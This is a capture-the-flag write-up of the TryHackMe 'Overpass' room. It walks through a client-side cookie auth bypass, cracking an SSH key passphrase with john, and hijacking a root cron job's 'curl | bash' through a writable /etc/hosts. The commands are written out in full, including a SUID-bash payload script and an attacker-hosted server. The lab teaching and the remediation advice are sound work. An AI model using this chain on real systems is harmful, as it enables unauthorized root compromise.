# TryHackMe — Overpass

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Date** | 2026-12-25 |
| **Skills** | Web enumeration, client-side authentication bypass, SSH private-key passphrase cracking, cron + writable `/etc/hosts` → RCE as root |

> Flags are redacted, following TryHackMe's write-up guidelines.

## Summary

The admin panel does its authentication **in client-side JavaScript**: the browser, not the server, decides whether you're logged in. Setting a `SessionToken` cookie to any value and loading `/admin` reveals an **encrypted SSH private key** for `james`. Crack the key's passphrase, SSH in, and find a root cron job that runs `curl overpass.thm/... | bash` every minute. Since `/etc/hosts` is **writable**, point `overpass.thm` at the attacker, serve a malicious script, and root runs it.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -Pn -oN ports.txt <TARGET>
sudo nmap -p 22,80 -sV -sC -Pn -oN services.txt <TARGET>
```

| Port | Service | Notes |
|---|---|---|
| 22 | OpenSSH 8.2p1 | Key-based login likely |
| 80 | Golang `net/http` server | Title "Overpass" (a password-manager site) |

## 2. Initial access — client-side auth bypass

Enumerating the web app surfaces a developer list (candidate usernames) and an admin login that loads **`login.js`**:

```js
const response = await postData("/api/login", creds)
const statusOrCookie = await response.text()
if (statusOrCookie === "Incorrect credentials") {
    loginStatus.textContent = "Incorrect Credentials"
} else {
    Cookies.set("SessionToken", statusOrCookie)
    window.location = "/admin"
}
```

The flaw: **the browser decides**. Any server response that isn't the literal string `Incorrect credentials` makes the JS set a `SessionToken` cookie and redirect to `/admin`. And `/admin` only checks that the cookie **exists**, not that it's valid. So no credentials are needed — just create the cookie:

1. DevTools → Application → Cookies, add `SessionToken = anything` for the target, path `/`.
2. Reload `/admin`.

The admin area now serves a note from "Paradox" and `james`'s **encrypted** RSA private key:

```
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,<REDACTED>
<REDACTED key body>
-----END RSA PRIVATE KEY-----
```

## 3. Cracking the key and SSH

`Proc-Type: 4,ENCRYPTED` means the key is passphrase-protected. Convert it to a hash and crack it (on Kali, not the target):

```bash
ssh2john id_rsa > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Then log in with the key and the cracked passphrase:

```bash
chmod 600 id_rsa
ssh -i id_rsa james@<TARGET>     # user flag in james's home
```

## 4. Privilege escalation — cron + writable /etc/hosts

`sudo -l` needs a password we don't have (we logged in by key), so skip it. SUID binaries are all normal. The crontab is the key:

```bash
cat /etc/crontab
# * * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash
```

Every minute, **root** downloads a script from the hostname **`overpass.thm`** and pipes it straight to `bash`. `overpass.thm` is a name, resolved via `/etc/hosts` — and that file is **writable**:

```bash
ls -l /etc/hosts      # writable by james
```

So point `overpass.thm` at the attacker and serve the script root expects. On **Kali**, recreate the exact URL path and host it on port 80:

```bash
mkdir -p downloads/src
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod +s /tmp/rootbash\n' > downloads/src/buildscript.sh
sudo python3 -m http.server 80
```

On the **target**, add the hosts entry (attacker's VPN IP):

```bash
echo "<MY_VPN_IP>  overpass.thm" >> /etc/hosts
```

Within a minute, root's cron fetches the attacker's `buildscript.sh` (visible as a GET in the web-server log) and runs it as root, dropping a SUID bash:

```bash
ls -la /tmp/rootbash     # -rwsr-sr-x root root
/tmp/rootbash -p         # id -> euid=0(root)
```

The root flag is in `/root/root.txt`.

## Attack chain

```
nmap → Go web app on :80
     → admin login does auth in JS → set SessionToken cookie → /admin
     → encrypted RSA key for james → ssh2john + john → passphrase → ssh james → user.txt
     → /etc/crontab: root runs `curl overpass.thm/...buildscript.sh | bash` every minute
     → /etc/hosts writable → point overpass.thm at attacker → serve buildscript.sh → root
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Authentication decided client-side | Validate the session **server-side** on every protected endpoint; never trust a cookie's mere presence |
| Encrypted key + weak passphrase served to any "logged-in" user | Don't expose private keys; use strong passphrases |
| Root cron pulls a script over HTTP and pipes to `bash` | Fetch over HTTPS with integrity checks, or ship the script locally; never `curl | bash` as root from a resolvable name |
| `/etc/hosts` writable by a normal user | Restrict it to root; name resolution is a trust boundary |

## Lessons learned

- **Read the login JS.** When the "logged in?" decision lives in the browser, you bypass it by setting the cookie yourself — no valid credentials needed.
- **`/admin` only checked the cookie existed**, not that it was valid. Presence ≠ validity.
- **`ssh2john` + john** cracks a passphrase-protected key, just like `gpg2john`/`zip2john`. Crack on Kali, not the victim.
- **`curl | bash` as root over a resolvable hostname is lethal when you control name resolution.** A writable `/etc/hosts` turns it into root RCE.
- **Match the exact URL path.** The cron requested `/downloads/src/buildscript.sh`, so the web root had to mirror that structure or root would get a 404.
- **The VPN IP changes per session.** A stale IP in `/etc/hosts` = root's curl goes nowhere; confirm `tun0` first.
